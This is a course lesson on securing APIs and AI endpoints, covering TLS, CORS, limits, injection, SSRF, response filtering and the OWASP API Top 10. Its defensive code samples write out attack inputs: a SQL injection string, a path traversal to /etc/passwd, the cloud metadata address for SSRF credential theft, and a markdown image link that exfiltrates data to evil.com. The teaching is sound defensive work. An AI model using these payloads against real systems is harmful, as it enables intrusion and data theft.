# 9: API security and OWASP

**[Topic 3: API and AI security](../README.md#topic-3-api-and-ai-security)** · **Sub-topic 9 of 12** · [All topics](../README.md) · [Exercises for Topic 3](exercises/tasks.md) · [For later](../../START_HERE.md#the-core-notes)

**Previous:** [8: Login and roles in FastAPI](../topic_02_authorization/08_fastapi_auth_project.md) · **Next:** [10: Managing secrets](10_secrets_management.md)

---

## Overview

Login and permissions are only one part. An API is publicly reachable, and within minutes of being switched on, programs from all over the world try it out. In this sub-topic, you learn the protection that every API needs, explained with the OWASP API Security Top 10, and with the special points of AI applications.

**After this sub-topic you can**

- explain what TLS protects and what it doesn't
- set up CORS correctly, and say what it isn't for
- limit size, number and duration of requests
- prevent SQL injection, SSRF and too much data in the response
- go through your own API with a checklist

**Why an AI Engineer needs it:** an AI endpoint is particularly attractive. Whoever finds an open one uses your model at your expense. And tools that load addresses or execute queries open exactly the holes that ordinary APIs closed years ago.

## 1. The path of a request

```mermaid
flowchart LR
    I["Internet"] --> T["TLS"]
    T --> G["Gateway:<br/>size, rate limits"]
    G --> A["Login"]
    A --> V["Check input"]
    V --> P["Permission,<br/>ownership"]
    P --> L["Your logic"]
    L --> O["Only needed fields<br/>in the response"]
```

**How to read this diagram**

A request comes from the internet, on the left, and passes through several stations until it reaches your logic.

1. **TLS:** the connection is encrypted.
2. **Gateway:** is the request too large? Are there too many from this address? This is a cheap check, and it turns most attacks away.
3. **Login:** who is it?
4. **Check the input:** do the fields and the lengths fit?
5. **Permission and ownership:** may this person do this, and does this document belong to them?
6. **Your logic** runs.
7. **Only the fields that are needed** go back.

Each station assumes that the previous one might have failed. If somebody gets past the gateway, the login is still there. This principle is called **defence in depth**.

Several layers, none of them perfect. Cheap checks come first, so that attacks are turned away before they reach the expensive model.

## 2. TLS: encryption in transit

**HTTPS** is HTTP over **TLS**. It ensures three things: nobody on the way can read, nobody can change anything, and the browser knows that it's really talking to your domain.

It does **not** protect against wrong permissions, against bad inputs or against data being stored unencrypted.

- Certificates are free from Let's Encrypt, or come from your cloud (on AWS: Certificate Manager).
- Redirect HTTP to HTTPS and set the header `Strict-Transport-Security`, so that the browser no longer even tries HTTP.
- Behind the load balancer as well: the path to your container, and above all to the database (`sslmode=verify-full`).
- Never switch off the check because of a certificate error (`verify=False`). In doing so, you remove precisely the protection against somebody in the middle.

## 3. CORS: often misunderstood

A browser forbids JavaScript on `evil.com` from reading responses from `api.example.com`. That's the **same-origin policy**. With **CORS**, your API makes exceptions, for example for your own frontend at another address:

```python
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from fastapi.testclient import TestClient

app = FastAPI()
app.add_middleware(CORSMiddleware,
                   allow_origins=["https://chat.example.com"],         # exact, no "*"
                   allow_credentials=True,
                   allow_methods=["GET", "POST"],
                   allow_headers=["Authorization", "Content-Type"])

@app.get("/me")
def me():
    return {"name": "Asha"}

client = TestClient(app)
for origin in ("https://chat.example.com", "https://evil.com"):
    r = client.get("/me", headers={"Origin": origin})
    print(origin, r.status_code, r.headers.get("access-control-allow-origin"))
```

```text
https://chat.example.com 200 https://chat.example.com
https://evil.com 200 None
```

Look closely: the second request **also got a 200**. CORS doesn't block anything on the server. It only tells the browser whether the page may read the response. Curl, Python and attackers ignore CORS completely.

So CORS isn't a protection for your API. It's a protection for your users' browsers. What protects your API is login and permissions.

The wrong setting is dangerous: whoever copies each origin back and allows cookies as well lets every website act in the name of your users.

```mermaid
sequenceDiagram
    participant P as page on evil.com
    participant B as browser
    participant A as api.example.com
    P->>B: fetch data from the API
    B->>A: request, with Origin: evil.com
    A-->>B: answer, allowed: app.example.com
    B--xP: not for you, blocked
    Note over B,A: Only the browser does this. A script without a browser gets the answer
```

**How to read this diagram**

A user has opened the page evil.com. This page tries to get data from your API. Time runs from top to bottom.

1. **The page asks the browser** to fetch the data.
2. **The browser sends the request** and adds where it comes from: `Origin: evil.com`.
3. **Your API answers** and says who may read it: only `app.example.com`.
4. **The browser compares the two** and keeps the answer from the page. That's the arrow with the cross.

Notice who does the blocking: the **browser**, and not your server. The request arrived and was even answered.

That's why the note at the end is so important. A script without a browser simply ignores CORS. So CORS protects your users' browsers, but it doesn't replace a login. If your API gives data to somebody without a login, CORS doesn't help.

## 4. Setting limits

Without limits, one single client can cripple or bankrupt your service. For an AI API, you need more of them than usual:

| Limit | Example | Protects against |
|---|---|---|
| Size of the request | 1 MB, uploads 20 MB | Full memory |
| Length of the text | 20,000 characters | A question with 500,000 tokens |
| Requests per minute | 30 per user | Trying things out, scripts |
| Requests at the same time | 3 per user | Blocked connections |
| Tokens per day | 200,000 per user | The bill |
| Output length | `max_tokens` | An endless answer |
| Duration | 60 seconds | Hanging requests |
| Page size | `limit` at most 100 | `?limit=10000000` |

```python
import time
from pydantic import BaseModel, ConfigDict, Field, ValidationError

class ChatIn(BaseModel):
    model_config = ConfigDict(extra="forbid")               # unknown fields are an error
    question: str = Field(min_length=1, max_length=20_000)
    conversation_id: int = Field(gt=0)

for body in ({"question": "How much leave?", "conversation_id": 1}, {"question": "x" * 30_000, "conversation_id": 1},
             {"question": "hi", "conversation_id": 1, "model": "the-most-expensive"}):
    try:
        ChatIn.model_validate(body); print("ok")
    except ValidationError as error:
        print(error.errors()[0]["loc"], error.errors()[0]["type"])

class TokenBucket:
    """rate per second, with a supply for short bursts."""
    def __init__(self, rate: float, size: int, clock=time.monotonic):
        self.rate, self.size, self.clock = rate, size, clock
        self.level, self.last = float(size), clock()
    def allow(self, cost: float = 1) -> bool:
        now = self.clock()
        self.level = min(self.size, self.level + (now - self.last) * self.rate)
        self.last = now
        if self.level < cost:
            return False
        self.level -= cost
        return True

t = 0.0
bucket = TokenBucket(rate=0.5, size=3, clock=lambda: t)
print([bucket.allow() for _ in range(5)])
t = 4.0
print([bucket.allow() for _ in range(3)])
```

```text
ok
('question',) string_too_long
('model',) extra_forbidden
[True, True, True, False, False]
[True, True, False]
```

If the user could choose the model through a field, that would be an invitation. `extra="forbid"` shows it.

With several servers, the counter belongs in Redis ([Caching with Redis](../../05_fastapi/topic_03_ai_api_patterns/10_redis_caching.md)). Answer with `429` and `Retry-After`.

## 5. Injection: data that become commands

The oldest rule in security: **never put foreign input together with commands.**

```python
import sqlite3

db = sqlite3.connect(":memory:")
db.executescript("CREATE TABLE docs(title, owner); INSERT INTO docs VALUES ('Leave policy','asha'), ('Salaries','hr');")
search = "x' OR '1'='1"

wrong = db.execute(f"SELECT title FROM docs WHERE owner = 'asha' AND title = '{search}'").fetchall()
right = db.execute("SELECT title FROM docs WHERE owner = 'asha' AND title = ?", (search,)).fetchall()
print(wrong, right)                    # [('Leave policy',), ('Salaries',)] []
```

The same applies to:

- **Shell:** `subprocess.run(["convert", name])` with a list, never `shell=True` with a text you've put together.
- **File paths:** `../../etc/passwd`. Check with `Path.resolve()` whether the result is still in the permitted folder ([Files and paths](../../01_python_basics/topic_03_data_and_errors/11_files_and_paths.md)).
- **HTML:** output of the model in a web page can contain a `<script>`. More on this below.
- **Prompts:** there, there's no clean separation at all. That's why it gets a sub-topic of its own ([11: Prompt injection and AI risks](11_prompt_injection.md)).

What the model writes is foreign input as well. SQL, commands, addresses and HTML from the model are checked just like those from a stranger.

## 6. SSRF: your server as a messenger

"Summarise this page for me: `http://169.254.169.254/latest/meta-data/`". Your server loads the address, and that's no website, but the internal service of the cloud, which on badly configured machines hands out credentials. This is called **server-side request forgery**.

Every tool that loads addresses has this problem ([Designing good tools](../../09_agents_and_mcp/topic_01_agent_foundations/03_tools_design.md)):

```python
import ipaddress
import socket
from urllib.parse import urlsplit

def check_url(url: str, resolve=lambda h: {a[4][0] for a in socket.getaddrinfo(h, 443)}) -> set[str]:
    parts = urlsplit(url)
    if parts.scheme != "https" or parts.username or parts.port not in (None, 443):
        raise ValueError("only ordinary https addresses are allowed")
    addresses = resolve(parts.hostname)
    for a in addresses:
        if not ipaddress.ip_address(a).is_global:
            raise ValueError(f"{parts.hostname} points to an internal address")
    return addresses

DNS = {"example.com": {"93.184.215.14"}, "trick.evil.com": {"169.254.169.254"}, "localhost": {"127.0.0.1"}}
for url in ("https://example.com/a", "http://example.com", "https://trick.evil.com/", "https://localhost/admin"):
    try:
        print("ok  ", url, check_url(url, DNS.get))
    except ValueError as error:
        print("stop", url, "|", error)
```

```text
ok   https://example.com/a {'93.184.215.14'}
stop http://example.com | only ordinary https addresses are allowed
stop https://trick.evil.com/ | trick.evil.com points to an internal address
stop https://localhost/admin | localhost points to an internal address
```

The name alone isn't enough: `trick.evil.com` looks harmless. What counts is the address behind it. Two loopholes remain: a **redirect** can lead to an internal address (don't follow it automatically, but check each step), and the name can point to something else on the second lookup (connect to the checked address). It's safest to have a proxy of its own for all outgoing requests, which only lets permitted targets through.

```mermaid
flowchart LR
    U["user: summarise this page<br/>http://169.254.169.254/..."] --> S["your server<br/>is inside the network"]
    S -->|"without a check"| M["internal service<br/>gives out credentials"]
    S -->|"with a check: address<br/>is private"| X["refused"]
```

**How to read this diagram**

Your assistant can summarise web pages. A user gives it an address, but it isn't a normal website.

1. **`169.254.169.254`** is an address that only works inside a cloud network. A service answers there that gives out credentials for the server.
2. **The attacker can't reach it** from outside. But **your server** can, because it's inside.
3. **Upper way, without a check:** your server fetches the "page" and kindly returns the credentials as a summary.
4. **Lower way, with a check:** your code looks up the address, sees that it's a private one, and refuses.

So the attacker uses your server as a messenger. Every function that fetches an address given by a user has this problem, including tools of an agent.

Check it after every redirect too. A harmless address can lead to a dangerous one.

## 7. Only what's needed in the response

```python
from pydantic import BaseModel

class UserOut(BaseModel):
    id: int
    name: str

row = {"id": 1, "name": "Asha", "password_hash": "$argon2id$...", "internal_note": "difficult customer"}
print(UserOut.model_validate(row).model_dump())        # {'id': 1, 'name': 'Asha'}
```

An own model for each response ([Request and response models](../../05_fastapi/topic_01_http_and_rest/04_request_and_response_models.md)). "The frontend doesn't show it" is no protection: everyone can see it in the developer tools of the browser.

The same in the other direction: an own model for each input, so that nobody can set `role: admin` or `is_verified: true` (**mass assignment**).

**Errors** reveal nothing outwards: no stack trace, no SQL, no paths. A short message plus a request ID, and the details in the log.

**Model output in a web page** is displayed as text or run through a sanitiser. Markdown with images is a particular trap: `![x](https://evil.com/?d=secret)` sends data out as soon as the browser loads the image. Allow images only from your own addresses.

## 8. OWASP API Security Top 10

OWASP collects the most frequent security problems. The list for APIs (edition 2023):

| | Name | In simple words |
|---|---|---|
| 1 | Broken Object Level Authorization | Changing the ID and seeing somebody else's data |
| 2 | Broken Authentication | Weak login, no limits for attempts |
| 3 | Broken Object Property Level Authorization | Too many fields in the response, or changeable ones |
| 4 | Unrestricted Resource Consumption | Limits are missing |
| 5 | Broken Function Level Authorization | An ordinary user can call administrator functions |
| 6 | Unrestricted Access to Sensitive Business Flows | Programs buy all the tickets |
| 7 | Server Side Request Forgery | Your server loads internal addresses |
| 8 | Security Misconfiguration | Debug mode, open storage, default passwords |
| 9 | Improper Inventory Management | The forgotten old version of the API |
| 10 | Unsafe Consumption of APIs | Trusting answers from other services blindly |

Three of the first five are about permissions. That's why you had this first.

## 9. A quick check of your own API

- [ ] Every endpoint without a token: 401? ([8: Login and roles in FastAPI](../topic_02_authorization/08_fastapi_auth_project.md))
- [ ] Every endpoint with somebody else's ID: 404?
- [ ] A body of 100 MB, a text of a million characters: rejected early?
- [ ] 1,000 requests in a minute: 429?
- [ ] An error on purpose: is there a stack trace in the response?
- [ ] `/docs` and `/openapi.json` publicly reachable: is that intended?
- [ ] Which ports are open to the internet? The database must not be among them.
- [ ] Known holes in packages: `uvx pip-audit`, and automatic updates.
- [ ] Do old versions and test systems still run somewhere?

## How an AI Engineer uses this

On Saturday, your prototype goes online, "just for the demo". On Monday, the bill is 1,900 dollars. In the log: 140,000 requests to `/chat` from three addresses.

What happened: the endpoint had no login. Somebody had found it with an automatic search and had resold it as "free AI access". That happens every day.

What you do:

1. Switch off the endpoint, and look at what else could have been reached.
2. Login in front of everything, limits per user, and a budget per day for the whole application.
3. An **alarm** when the costs of an hour are three times as high as usual ([Tracing and monitoring](../../08_evals_and_observability/topic_03_evals_in_production/08_tracing_and_monitoring.md)).
4. A spending limit at the model provider, as the last net.
5. The list from section 9 as a condition before anything goes online, also for demos.

## Common mistakes

- "Nobody knows the address." Programs find it within hours.
- CORS as access protection.
- `allow_origins=["*"]` out of convenience.
- `verify=False` because of a certificate error.
- Limits for requests, but not for tokens.
- An agent with a tool that loads any address.
- Output of the model unfiltered in HTML or SQL.

## Interview questions with answers

**Question 1: What does CORS do, and what doesn't it?**

**Answer:** Browsers forbid a page from reading responses of another domain. With CORS headers, a server permits it for certain origins. It's enforced by the browser alone. Programs outside a browser don't care about it, so it doesn't protect the API from access. A wrong configuration, above all any origin together with cookies, makes it possible for foreign websites to read data in the name of logged-in users. For APIs, I use an exact list of origins, and protection comes from login and permissions.

**Why it matters:** Many think of CORS as a firewall.

**Real example:** Somebody had "fixed" a CORS error by copying each origin back. A penetration test made a proof of data theft out of it in five minutes.

**Follow-up:** What's a preflight? **Answer:** For requests that aren't simple, for example with an `Authorization` header, the browser first asks with `OPTIONS` whether they're allowed.

---

**Question 2: How do you protect a public AI endpoint from abuse?**

**Answer:** In layers. No access without a login. Limits for size, text length, requests per minute, simultaneous requests and tokens per day, per user and for the whole application. The model and `max_tokens` are fixed by the server. The input passes a check. Tools that load addresses refuse internal targets. Costs are measured per user, there's an alarm for unusual values, and a hard limit at the provider.

**Why it matters:** The interviewer wants to hear that you think of costs as a security topic.

**Real example:** An open demo cost us 1,900 dollars in a weekend. Since then, there's been no demo without a login.

**Follow-up:** What if it has to be usable without registration? **Answer:** Then a small number per browser and IP address, a check against bots, the cheapest model, short answers, and a small daily budget for all of them together. When it's used up, there's a friendly message.

### More questions, short answers

1. **What does TLS protect?** The path: reading along, changing, and impersonating the server.
2. **What's SSRF?** An attacker gets your server to call internal addresses.
3. **How do you prevent SQL injection?** Parameters instead of putting text together.
4. **What's mass assignment?** Setting additional fields such as `role` that weren't meant to be changeable.

## Quick revision

- TLS everywhere, never `verify=False`.
- CORS protects browsers, not APIs.
- Limits for size, number, time, tokens.
- Data never become commands. Model output is foreign input.
- Response models, errors without details.
- The most frequent mistake: permissions per object.

## Quick self-check

1. `curl` gets data although the origin isn't permitted in CORS. Is that a mistake?
2. Your tool checks the URL and then follows a redirect. What's the danger?
3. Which two limits in the table does an ordinary web API not have?

<details>
<summary>Answers</summary>

1. No. CORS only applies in the browser. If the data need protection, a login is missing.
2. The checked address redirects to an internal one. Each step has to be checked.
3. Tokens per day and output length.

</details>

## Resources

- [OWASP API Security Top 10](https://owasp.org/API-Security/): each point with examples
- [MDN: CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS): the details, well explained
- [PortSwigger Web Security Academy](https://portswigger.net/web-security): free exercises on SSRF, injection and more

---

**Practise:** [the exercises for Topic 3](exercises/tasks.md) cover all the sub-topics of API and AI security.

**Previous:** [8: Login and roles in FastAPI](../topic_02_authorization/08_fastapi_auth_project.md) · **Next:** [10: Managing secrets](10_secrets_management.md)

*Last checked: December 2026 · [What was tested](../../START_HERE.md#what-was-tested-and-what-wasnt) · [Report a mistake](https://github.com/bharadwajnadiminti/ai-journey/issues/new?title=Mistake%20in%2010_auth_and_ai_security/topic_03_api_and_ai_security/09_api_security.md)*
